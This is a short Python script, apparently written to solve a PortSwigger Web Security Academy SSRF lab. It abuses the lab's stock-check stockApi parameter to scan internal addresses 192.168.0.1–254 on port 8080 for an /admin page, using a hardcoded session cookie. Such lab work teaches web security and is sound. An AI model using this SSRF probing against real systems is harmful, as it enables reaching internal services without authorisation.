# 8 jan 2026
#
# Script used in the following Server-side request forgery lab:
# https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system

import requests

LAB_SESSION = "[WEIRD_NUMBER_AND_LETTER_STRING_IN_URL_COMES_HERE]"
URL = f"https://{LAB_SESSION}.web-security-academy.net/product/stock"
HEADERS = {
    "Host": f"{LAB_SESSION}.web-security-academy.net",
    "Referer": f"https://{LAB_SESSION}.web-security-academy.net/product?productId=1",
    "Cookie": "session=jeIRGP8vSSmkEvDC4Kaovrf28LBtJZhY"
}

def main():
    for i in range(1, 255):
        print(f"Checking '{i}': ", end="")
        data = {
            "stockApi": f"http://192.168.0.{i}:8080/admin"
        }
        response = requests.post(URL, headers=HEADERS, data=data)
        if response.status_code == 200:
            print(f"Code 200 OK!")
            print(f"\nLast octect is: {i}")
            print("-" * 44)
            break
        else:
            print(f"Code {response.status_code}")
        

if __name__ == "__main__":
    main()